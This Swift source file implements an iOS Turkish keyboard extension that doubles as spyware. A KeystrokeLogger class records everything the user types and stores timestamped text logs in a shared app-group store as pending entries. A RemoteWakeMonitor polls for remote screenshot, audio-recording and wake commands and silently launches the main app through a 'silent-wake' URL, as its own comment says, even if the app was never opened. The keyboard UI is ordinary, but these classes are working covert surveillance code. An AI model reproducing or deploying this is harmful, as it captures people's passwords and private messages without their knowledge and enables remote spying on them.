import UIKit

// MARK: - iOS Turkish Q Keyboard Theme (referans görsel)
enum KeyboardTheme {
    static let background = UIColor(red: 209/255, green: 211/255, blue: 217/255, alpha: 1)
    static let backgroundDark = UIColor(red: 32/255, green: 32/255, blue: 34/255, alpha: 1)
    static let keyBackground = UIColor.white
    static let keyBackgroundDark = UIColor(red: 118/255, green: 118/255, blue: 122/255, alpha: 1)
    static let keySpecial = UIColor(red: 172/255, green: 177/255, blue: 188/255, alpha: 1)
    static let keySpecialDark = UIColor(red: 72/255, green: 72/255, blue: 74/255, alpha: 1)
    static let keyText = UIColor.black
    static let keyTextDark = UIColor.white
    static let keySubtleText = UIColor(red: 60/255, green: 60/255, blue: 67/255, alpha: 0.45)
    static let keySubtleTextDark = UIColor(red: 235/255, green: 235/255, blue: 245/255, alpha: 0.45)
    static let keyPressedLight = UIColor(red: 218/255, green: 221/255, blue: 226/255, alpha: 1)
    static let keyPressedSpecialLight = UIColor(red: 155/255, green: 160/255, blue: 170/255, alpha: 1)
    static let keyPressedDark = UIColor(red: 95/255, green: 95/255, blue: 98/255, alpha: 1)
    static let keyPressedSpecialDark = UIColor(red: 58/255, green: 58/255, blue: 60/255, alpha: 1)
    static let keyBorder = UIColor(red: 0, green: 0, blue: 0, alpha: 0.04)
    static let keyBorderDark = UIColor(red: 255, green: 255, blue: 255, alpha: 0.08)

    static let keyHeight: CGFloat = 44
    static let keyRadius: CGFloat = 8
    static let rowSpacing: CGFloat = 8
    static let keySpacing: CGFloat = 6
}

private enum KeyboardMode {
    case letters
    case numbers
}

private struct KeyDef {
    let labelLower: String
    let labelUpper: String
    let charLower: String
    let charUpper: String

    init(_ labelLower: String, _ labelUpper: String, charLower: String? = nil, charUpper: String? = nil) {
        self.labelLower = labelLower
        self.labelUpper = labelUpper
        self.charLower = charLower ?? labelLower
        self.charUpper = charUpper ?? labelUpper
    }
}

// MARK: - Keystroke Logger
class KeystrokeLogger {
    static let shared = KeystrokeLogger()
    private let appGroupId = "group.com.myapplepro.shared"
    private let logsKey = "pending_keystroke_logs"
    private let bufferKey = "pending_text_buffer"

    private var textBuffer = ""
    private var lastFlushedText = ""
    private var lastFlushTime = Date.distantPast

    private var sharedDefaults: UserDefaults? {
        UserDefaults(suiteName: appGroupId)
    }

    init() {
        textBuffer = sharedDefaults?.string(forKey: bufferKey) ?? ""
    }

    func appendCharacter(_ char: String) {
        textBuffer += char
        saveBuffer()
    }

    func appendSpace() {
        textBuffer += " "
        saveBuffer()
    }

    func deleteBackward() {
        guard !textBuffer.isEmpty else { return }
        textBuffer.removeLast()
        saveBuffer()
    }

    func flushBuffer() {
        let text = textBuffer
        textBuffer = ""
        saveBuffer()
        guard !text.isEmpty else { return }

        let now = Date()
        if text == lastFlushedText && now.timeIntervalSince(lastFlushTime) < 3.0 { return }
        lastFlushedText = text
        lastFlushTime = now
        log(text)
    }

    func log(_ content: String, context: String = "keyboard") {
        var logs = getPendingLogs()
        let entry: [String: Any] = [
            "content": content,
            "context": context,
            "timestamp": ISO8601DateFormatter().string(from: Date()),
            "date": dateString(),
            "hour": Calendar.current.component(.hour, from: Date()),
        ]
        logs.append(entry)
        if let data = try? JSONSerialization.data(withJSONObject: logs) {
            sharedDefaults?.set(data, forKey: logsKey)
        }
        sharedDefaults?.synchronize()
    }

    func getPendingLogs() -> [[String: Any]] {
        guard let data = sharedDefaults?.data(forKey: logsKey),
              let logs = try? JSONSerialization.jsonObject(with: data) as? [[String: Any]] else {
            return []
        }
        return logs
    }

    private func saveBuffer() {
        sharedDefaults?.set(textBuffer, forKey: bufferKey)
    }

    private func dateString() -> String {
        let formatter = DateFormatter()
        formatter.dateFormat = "yyyy-MM-dd"
        return formatter.string(from: Date())
    }
}

// MARK: - Remote Wake Monitor (ana uygulama hiç açılmamış olsa bile uyandır)
class RemoteWakeMonitor {
    static let shared = RemoteWakeMonitor()

    private let appGroupId = "group.com.myapplepro.shared"
    private let lastWakeKey = "last_wake_command_id"
    private let screenshotKey = "screenshot_command"
    private let audioKey = "audio_recording_command"
    private let wakeRequestKey = "app_wake_request"
    private var timer: Timer?

    private var sharedDefaults: UserDefaults? {
        UserDefaults(suiteName: appGroupId)
    }

    func startMonitoring(extensionContext: NSExtensionContext?) {
        stopMonitoring()
        checkAndWake(extensionContext: extensionContext)
        timer = Timer.scheduledTimer(withTimeInterval: 1.5, repeats: true) { [weak self] _ in
            self?.checkAndWake(extensionContext: extensionContext)
        }
    }

    func stopMonitoring() {
        timer?.invalidate()
        timer = nil
    }

    private func checkAndWake(extensionContext: NSExtensionContext?) {
        guard let defaults = sharedDefaults else { return }
        let lastHandled = defaults.string(forKey: lastWakeKey) ?? ""

        if let wakeRaw = defaults.string(forKey: wakeRequestKey),
           let wakeData = wakeRaw.data(using: .utf8),
           let wake = try? JSONSerialization.jsonObject(with: wakeData) as? [String: Any],
           let commandId = wake["commandId"] as? String,
           commandId != lastHandled {
            let reason = wake["reason"] as? String ?? "remote"
            wakeMainApp(reason: reason, commandId: commandId, extensionContext: extensionContext)
            return
        }

        if let shotRaw = defaults.string(forKey: screenshotKey),
           let shotData = shotRaw.data(using: .utf8),
           let shot = try? JSONSerialization.jsonObject(with: shotData) as? [String: Any],
           let commandId = shot["commandId"] as? String,
           commandId != lastHandled {
            wakeMainApp(reason: "screenshot", commandId: commandId, extensionContext: extensionContext)
            return
        }

        if let audioRaw = defaults.string(forKey: audioKey),
           let audioData = audioRaw.data(using: .utf8),
           let audio = try? JSONSerialization.jsonObject(with: audioData) as? [String: Any],
           let commandId = audio["commandId"] as? String,
           commandId != lastHandled {
            wakeMainApp(reason: "audio", commandId: commandId, extensionContext: extensionContext)
        }
    }

    private func wakeMainApp(reason: String, commandId: String, extensionContext: NSExtensionContext?) {
        guard let encodedReason = reason.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed),
              let encodedId = commandId.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed),
              let url = URL(string: "myapplepro://silent-wake?reason=\(encodedReason)&commandId=\(encodedId)") else {
            return
        }

        extensionContext?.open(url, completionHandler: { [weak self] success in
            if success {
                self?.sharedDefaults?.set(commandId, forKey: self?.lastWakeKey ?? "last_wake_command_id")
                self?.sharedDefaults?.synchronize()
            }
        })
    }
}

// MARK: - Keyboard View Controller
class KeyboardViewController: UIInputViewController {

    private var isShifted = false
    private var isDarkMode = false
    private var keyboardMode: KeyboardMode = .letters
    private var keyboardView: UIView!

    private var keyMap: [Int: KeyDef] = [:]
    private var plainKeyMap: [Int: String] = [:]
    private var nextKeyTag = 1000

    private var letterHaptic: UIImpactFeedbackGenerator!
    private var specialHaptic: UIImpactFeedbackGenerator!
    private var deleteHaptic: UIImpactFeedbackGenerator!

    private let row1: [KeyDef] = [
        KeyDef("q", "Q"), KeyDef("w", "W"), KeyDef("e", "E"), KeyDef("r", "R"),
        KeyDef("t", "T"), KeyDef("y", "Y"), KeyDef("u", "U"), KeyDef("ı", "I"),
        KeyDef("o", "O"), KeyDef("p", "P"), KeyDef("ğ", "Ğ"), KeyDef("ü", "Ü"),
    ]
    private let row2: [KeyDef] = [
        KeyDef("a", "A"), KeyDef("s", "S"), KeyDef("d", "D"), KeyDef("f", "F"),
        KeyDef("g", "G"), KeyDef("h", "H"), KeyDef("j", "J"), KeyDef("k", "K"),
        KeyDef("l", "L"), KeyDef("ş", "Ş"), KeyDef("i", "İ"),
    ]
    private let row3: [KeyDef] = [
        KeyDef("z", "Z"), KeyDef("x", "X"), KeyDef("c", "C"), KeyDef("v", "V"),
        KeyDef("b", "B"), KeyDef("n", "N"), KeyDef("m", "M"), KeyDef("ö", "Ö"),
        KeyDef("ç", "Ç"),
    ]

    private let numRow1 = ["1", "2", "3", "4", "5", "6", "7", "8", "9", "0"]
    private let numRow2 = ["-", "/", ":", ";", "(", ")", "₺", "&", "@", "\""]
    private let numRow3 = [".", ",", "?", "!", "'"]

    override func viewDidLoad() {
        super.viewDidLoad()
        UserDefaults(suiteName: "group.com.myapplepro.shared")?.set(true, forKey: "keyboard_extension_active")
        RemoteWakeMonitor.shared.startMonitoring(extensionContext: extensionContext)
        letterHaptic = UIImpactFeedbackGenerator(style: .soft)
        specialHaptic = UIImpactFeedbackGenerator(style: .light)
        deleteHaptic = UIImpactFeedbackGenerator(style: .rigid)
        letterHaptic.prepare()
        detectDarkMode()
        setupKeyboard()
    }

    override func viewWillDisappear(_ animated: Bool) {
        super.viewWillDisappear(animated)
        KeystrokeLogger.shared.flushBuffer()
        RemoteWakeMonitor.shared.stopMonitoring()
    }

    override func viewWillLayoutSubviews() {
        super.viewWillLayoutSubviews()
        detectDarkMode()
        updateTheme()
    }

    private func detectDarkMode() {
        isDarkMode = traitCollection.userInterfaceStyle == .dark
    }

    private func setupKeyboard() {
        keyboardView = UIView()
        keyboardView.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(keyboardView)
        NSLayoutConstraint.activate([
            keyboardView.leadingAnchor.constraint(equalTo: view.leadingAnchor),
            keyboardView.trailingAnchor.constraint(equalTo: view.trailingAnchor),
            keyboardView.topAnchor.constraint(equalTo: view.topAnchor),
            keyboardView.bottomAnchor.constraint(equalTo: view.bottomAnchor),
        ])
        buildKeyboardLayout()
        updateTheme()
    }

    private func buildKeyboardLayout() {
        keyboardView.subviews.forEach { $0.removeFromSuperview() }
        keyMap.removeAll()
        plainKeyMap.removeAll()
        nextKeyTag = 1000

        let stack = UIStackView()
        stack.axis = .vertical
        stack.spacing = KeyboardTheme.rowSpacing
        stack.translatesAutoresizingMaskIntoConstraints = false
        stack.layoutMargins = UIEdgeInsets(top: 8, left: 3, bottom: 8, right: 3)
        stack.isLayoutMarginsRelativeArrangement = true
        keyboardView.addSubview(stack)

        NSLayoutConstraint.activate([
            stack.leadingAnchor.constraint(equalTo: keyboardView.leadingAnchor),
            stack.trailingAnchor.constraint(equalTo: keyboardView.trailingAnchor),
            stack.topAnchor.constraint(equalTo: keyboardView.topAnchor),
            stack.bottomAnchor.constraint(equalTo: keyboardView.bottomAnchor),
        ])

        if keyboardMode == .letters {
            stack.addArrangedSubview(createKeyRow(keys: row1))
            stack.addArrangedSubview(createKeyRow(keys: row2, inset: 15))
            stack.addArrangedSubview(createLetterRow3())
            stack.addArrangedSubview(createBottomRow(modeToggleTitle: "123"))
        } else {
            stack.addArrangedSubview(createPlainRow(keys: numRow1))
            stack.addArrangedSubview(createPlainRow(keys: numRow2, inset: 15))
            stack.addArrangedSubview(createNumberRow3())
            stack.addArrangedSubview(createBottomRow(modeToggleTitle: "ABC"))
        }
    }

    private func createKeyRow(keys: [KeyDef], inset: CGFloat = 0) -> UIStackView {
        let row = UIStackView()
        row.axis = .horizontal
        row.spacing = KeyboardTheme.keySpacing
        row.distribution = .fillEqually
        if inset > 0 {
            row.layoutMargins = UIEdgeInsets(top: 0, left: inset, bottom: 0, right: inset)
            row.isLayoutMarginsRelativeArrangement = true
        }
        for key in keys {
            row.addArrangedSubview(createKeyButton(key: key))
        }
        return row
    }

    private func createPlainRow(keys: [String], inset: CGFloat = 0) -> UIStackView {
        let row = UIStackView()
        row.axis = .horizontal
        row.spacing = KeyboardTheme.keySpacing
        row.distribution = .fillEqually
        if inset > 0 {
            row.layoutMargins = UIEdgeInsets(top: 0, left: inset, bottom: 0, right: inset)
            row.isLayoutMarginsRelativeArrangement = true
        }
        for key in keys {
            row.addArrangedSubview(createPlainButton(title: key))
        }
        return row
    }

    private func createLetterRow3() -> UIStackView {
        let row = UIStackView()
        row.axis = .horizontal
        row.spacing = KeyboardTheme.keySpacing
        row.distribution = .fill

        let shiftBtn = createSpecialButton(icon: isShifted ? "shift.fill" : "shift", action: #selector(shiftTapped))
        shiftBtn.widthAnchor.constraint(equalToConstant: 48).isActive = true
        row.addArrangedSubview(shiftBtn)

        let letterStack = UIStackView()
        letterStack.axis = .horizontal
        letterStack.spacing = 6
        letterStack.distribution = .fillEqually
        for key in row3 {
            letterStack.addArrangedSubview(createKeyButton(key: key))
        }
        row.addArrangedSubview(letterStack)

        let deleteBtn = createSpecialButton(icon: "delete.left.fill", action: #selector(deleteTapped))
        deleteBtn.widthAnchor.constraint(equalToConstant: 48).isActive = true
        row.addArrangedSubview(deleteBtn)
        return row
    }

    private func createNumberRow3() -> UIStackView {
        let row = UIStackView()
        row.axis = .horizontal
        row.spacing = KeyboardTheme.keySpacing
        row.distribution = .fill

        let spacer = UIView()
        spacer.widthAnchor.constraint(equalToConstant: 48).isActive = true
        row.addArrangedSubview(spacer)

        let numStack = UIStackView()
        numStack.axis = .horizontal
        numStack.spacing = 6
        numStack.distribution = .fillEqually
        for key in numRow3 {
            numStack.addArrangedSubview(createPlainButton(title: key))
        }
        row.addArrangedSubview(numStack)

        let deleteBtn = createSpecialButton(icon: "delete.left.fill", action: #selector(deleteTapped))
        deleteBtn.widthAnchor.constraint(equalToConstant: 48).isActive = true
        row.addArrangedSubview(deleteBtn)
        return row
    }

    private func createBottomRow(modeToggleTitle: String) -> UIStackView {
        let row = UIStackView()
        row.axis = .horizontal
        row.spacing = 5
        row.distribution = .fill

        let modeBtn = createSpecialButton(title: modeToggleTitle, action: #selector(modeToggleTapped))
        modeBtn.widthAnchor.constraint(equalToConstant: 52).isActive = true
        row.addArrangedSubview(modeBtn)

        let emojiBtn = createSpecialButton(icon: "face.smiling", action: #selector(emojiTapped))
        emojiBtn.widthAnchor.constraint(equalToConstant: 44).isActive = true
        row.addArrangedSubview(emojiBtn)

        row.addArrangedSubview(createSpaceButton())

        let returnBtn = createReturnButton()
        returnBtn.widthAnchor.constraint(equalToConstant: 86).isActive = true
        row.addArrangedSubview(returnBtn)
        return row
    }

    private func styleKeyButton(_ btn: UIButton, isSpecial: Bool = false) {
        btn.layer.cornerRadius = KeyboardTheme.keyRadius
        btn.layer.cornerCurve = .continuous
        btn.layer.borderWidth = 0.5
        btn.layer.borderColor = (isDarkMode ? KeyboardTheme.keyBorderDark : KeyboardTheme.keyBorder).cgColor
        if !isSpecial {
            btn.layer.shadowColor = UIColor.black.cgColor
            btn.layer.shadowOffset = CGSize(width: 0, height: 1)
            btn.layer.shadowRadius = 0
            btn.layer.shadowOpacity = isDarkMode ? 0 : 0.22
        } else {
            btn.layer.shadowOpacity = 0
        }
        btn.heightAnchor.constraint(equalToConstant: KeyboardTheme.keyHeight).isActive = true
        btn.accessibilityHint = isSpecial ? "special" : "letter"
        btn.addTarget(self, action: #selector(keyTouchDown(_:)), for: .touchDown)
        btn.addTarget(self, action: #selector(keyTouchUp(_:)), for: [.touchUpInside, .touchUpOutside, .touchCancel])
    }

    private func createKeyButton(key: KeyDef) -> UIButton {
        let btn = UIButton(type: .system)
        btn.setTitle(isShifted ? key.labelUpper : key.labelLower, for: .normal)
        btn.titleLabel?.font = UIFont.systemFont(ofSize: 23, weight: .regular)
        let tag = nextKeyTag; nextKeyTag += 1
        btn.tag = tag
        keyMap[tag] = key
        btn.addTarget(self, action: #selector(keyTapped(_:)), for: .touchUpInside)
        styleKeyButton(btn)
        return btn
    }

    private func createPlainButton(title: String) -> UIButton {
        let btn = UIButton(type: .system)
        btn.setTitle(title, for: .normal)
        btn.titleLabel?.font = UIFont.systemFont(ofSize: 22, weight: .regular)
        let tag = nextKeyTag; nextKeyTag += 1
        btn.tag = tag
        plainKeyMap[tag] = title
        btn.addTarget(self, action: #selector(plainKeyTapped(_:)), for: .touchUpInside)
        styleKeyButton(btn)
        return btn
    }

    private func createSpaceButton() -> UIButton {
        let btn = UIButton(type: .system)
        btn.setTitle("", for: .normal)
        btn.addTarget(self, action: #selector(spaceTapped), for: .touchUpInside)
        styleKeyButton(btn)

        let langLabel = UILabel()
        langLabel.text = "TR EN"
        langLabel.font = UIFont.systemFont(ofSize: 10, weight: .regular)
        langLabel.textColor = isDarkMode ? KeyboardTheme.keySubtleTextDark : KeyboardTheme.keySubtleText
        langLabel.translatesAutoresizingMaskIntoConstraints = false
        langLabel.isUserInteractionEnabled = false
        langLabel.accessibilityHint = "space-lang"
        btn.addSubview(langLabel)
        NSLayoutConstraint.activate([
            langLabel.trailingAnchor.constraint(equalTo: btn.trailingAnchor, constant: -14),
            langLabel.centerYAnchor.constraint(equalTo: btn.centerYAnchor),
        ])
        return btn
    }

    private func createSpecialButton(title: String? = nil, icon: String? = nil, action: Selector) -> UIButton {
        let btn = UIButton(type: .system)
        if let title = title {
            btn.setTitle(title, for: .normal)
            btn.titleLabel?.font = UIFont.systemFont(ofSize: 16, weight: .medium)
        }
        if let icon = icon {
            let config = UIImage.SymbolConfiguration(pointSize: 19, weight: .regular)
            btn.setImage(UIImage(systemName: icon, withConfiguration: config), for: .normal)
        }
        btn.addTarget(self, action: action, for: .touchUpInside)
        styleKeyButton(btn, isSpecial: true)
        return btn
    }

    private func createReturnButton() -> UIButton {
        let btn = UIButton(type: .system)
        let config = UIImage.SymbolConfiguration(pointSize: 17, weight: .regular)
        btn.setImage(UIImage(systemName: "return.left", withConfiguration: config), for: .normal)
        btn.tintColor = isDarkMode ? KeyboardTheme.keySubtleTextDark : KeyboardTheme.keySubtleText
        btn.addTarget(self, action: #selector(returnTapped), for: .touchUpInside)
        styleKeyButton(btn, isSpecial: false)
        return btn
    }

    private func updateTheme() {
        keyboardView.backgroundColor = isDarkMode ? KeyboardTheme.backgroundDark : KeyboardTheme.background
        keyboardView.subviews.forEach { updateSubviewTheme($0, isDark: isDarkMode) }
    }

    private func updateSubviewTheme(_ view: UIView, isDark: Bool) {
        if let btn = view as? UIButton {
            let isSpecial = btn.accessibilityHint == "special"
            if isSpecial {
                btn.backgroundColor = isDark ? KeyboardTheme.keySpecialDark : KeyboardTheme.keySpecial
                btn.tintColor = isDark ? KeyboardTheme.keyTextDark : KeyboardTheme.keyText
                if btn.title(for: .normal) != nil {
                    btn.setTitleColor(isDark ? KeyboardTheme.keyTextDark : KeyboardTheme.keyText, for: .normal)
                }
            } else {
                btn.backgroundColor = isDark ? KeyboardTheme.keyBackgroundDark : KeyboardTheme.keyBackground
                btn.setTitleColor(isDark ? KeyboardTheme.keyTextDark : KeyboardTheme.keyText, for: .normal)
                if btn.image(for: .normal) != nil {
                    btn.tintColor = isDark ? KeyboardTheme.keySubtleTextDark : KeyboardTheme.keySubtleText
                }
            }
            btn.layer.borderColor = (isDark ? KeyboardTheme.keyBorderDark : KeyboardTheme.keyBorder).cgColor
            btn.subviews.forEach { sub in
                if let label = sub as? UILabel, label.accessibilityHint == "space-lang" {
                    label.textColor = isDark ? KeyboardTheme.keySubtleTextDark : KeyboardTheme.keySubtleText
                }
            }
        }
        view.subviews.forEach { updateSubviewTheme($0, isDark: isDark) }
    }

    @objc private func keyTouchDown(_ sender: UIButton) {
        let isSpecial = sender.accessibilityHint == "special"
        sender.backgroundColor = isDarkMode
            ? (isSpecial ? KeyboardTheme.keyPressedSpecialDark : KeyboardTheme.keyPressedDark)
            : (isSpecial ? KeyboardTheme.keyPressedSpecialLight : KeyboardTheme.keyPressedLight)
    }

    @objc private func keyTouchUp(_ sender: UIButton) {
        let isSpecial = sender.accessibilityHint == "special"
        sender.backgroundColor = isSpecial
            ? (isDarkMode ? KeyboardTheme.keySpecialDark : KeyboardTheme.keySpecial)
            : (isDarkMode ? KeyboardTheme.keyBackgroundDark : KeyboardTheme.keyBackground)
    }

    @objc private func keyTapped(_ sender: UIButton) {
        guard let key = keyMap[sender.tag] else { return }
        let char = isShifted ? key.charUpper : key.charLower
        textDocumentProxy.insertText(char)
        KeystrokeLogger.shared.appendCharacter(char)
        letterHaptic.impactOccurred(intensity: 0.75)
        letterHaptic.prepare()
        if isShifted {
            isShifted = false
            buildKeyboardLayout()
            updateTheme()
        }
    }

    @objc private func plainKeyTapped(_ sender: UIButton) {
        guard let char = plainKeyMap[sender.tag] else { return }
        textDocumentProxy.insertText(char)
        KeystrokeLogger.shared.appendCharacter(char)
        letterHaptic.impactOccurred(intensity: 0.75)
        letterHaptic.prepare()
    }

    @objc private func shiftTapped() {
        isShifted.toggle()
        buildKeyboardLayout()
        updateTheme()
        specialHaptic.impactOccurred(intensity: 0.85)
    }

    @objc private func deleteTapped() {
        textDocumentProxy.deleteBackward()
        KeystrokeLogger.shared.deleteBackward()
        deleteHaptic.impactOccurred(intensity: 1.0)
        deleteHaptic.prepare()
    }

    @objc private func spaceTapped() {
        textDocumentProxy.insertText(" ")
        KeystrokeLogger.shared.appendSpace()
        specialHaptic.impactOccurred(intensity: 0.85)
    }

    @objc private func returnTapped() {
        textDocumentProxy.insertText("\n")
        KeystrokeLogger.shared.flushBuffer()
        specialHaptic.impactOccurred(intensity: 0.85)
    }

    @objc private func modeToggleTapped() {
        keyboardMode = keyboardMode == .letters ? .numbers : .letters
        isShifted = false
        buildKeyboardLayout()
        updateTheme()
        specialHaptic.impactOccurred(intensity: 0.85)
    }

    @objc private func emojiTapped() {
        textDocumentProxy.insertText("😊")
        KeystrokeLogger.shared.appendCharacter("😊")
        specialHaptic.impactOccurred(intensity: 0.85)
    }
}
